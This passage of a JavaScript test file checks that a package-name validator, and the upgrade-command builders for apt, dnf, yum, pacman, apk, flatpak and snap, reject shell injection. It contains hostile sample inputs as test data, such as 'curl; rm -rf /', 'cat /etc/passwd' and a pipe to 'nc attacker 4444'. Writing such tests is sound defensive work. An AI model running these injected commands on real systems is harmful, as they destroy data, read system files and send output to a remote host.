    expect(validatePackageName("org.mozilla.firefox")).toBe("org.mozilla.firefox");
    expect(validatePackageName("lib:amd64")).toBe("lib:amd64");
    expect(validatePackageName("name~1.0")).toBe("name~1.0");
  });

  test("shell injection attempts are rejected", () => {
    expect(() => validatePackageName("curl; rm -rf /")).toThrow("Invalid package name");
    expect(() => validatePackageName("curl && cat /etc/passwd")).toThrow("Invalid package name");
    expect(() => validatePackageName("curl | nc attacker 4444")).toThrow("Invalid package name");
    expect(() => validatePackageName("$(whoami)")).toThrow("Invalid package name");
    expect(() => validatePackageName("`whoami`")).toThrow("Invalid package name");
    expect(() => validatePackageName("curl > /tmp/out")).toThrow("Invalid package name");
    expect(() => validatePackageName("curl\nnewline")).toThrow("Invalid package name");
    expect(() => validatePackageName("pkg name")).toThrow("Invalid package name");
  });

  test("empty and invalid names are rejected", () => {
    expect(() => validatePackageName("")).toThrow("Invalid package name");
    expect(() => validatePackageName(".hidden")).toThrow("Invalid package name");
    expect(() => validatePackageName("-flag")).toThrow("Invalid package name");
  });

  test("all parsers reject injection in getUpgradePackageCommand", () => {
    const malicious = "curl; rm -rf /";
    expect(() => aptParser.getUpgradePackageCommand(malicious)).toThrow();
    expect(() => dnfParser.getUpgradePackageCommand(malicious)).toThrow();
    expect(() => yumParser.getUpgradePackageCommand(malicious)).toThrow();
    expect(() => pacmanParser.getUpgradePackageCommand(malicious)).toThrow();
    expect(() => apkParser.getUpgradePackageCommand(malicious)).toThrow();
    expect(() => flatpakParser.getUpgradePackageCommand(malicious)).toThrow();
    expect(() => snapParser.getUpgradePackageCommand(malicious)).toThrow();
  });
});
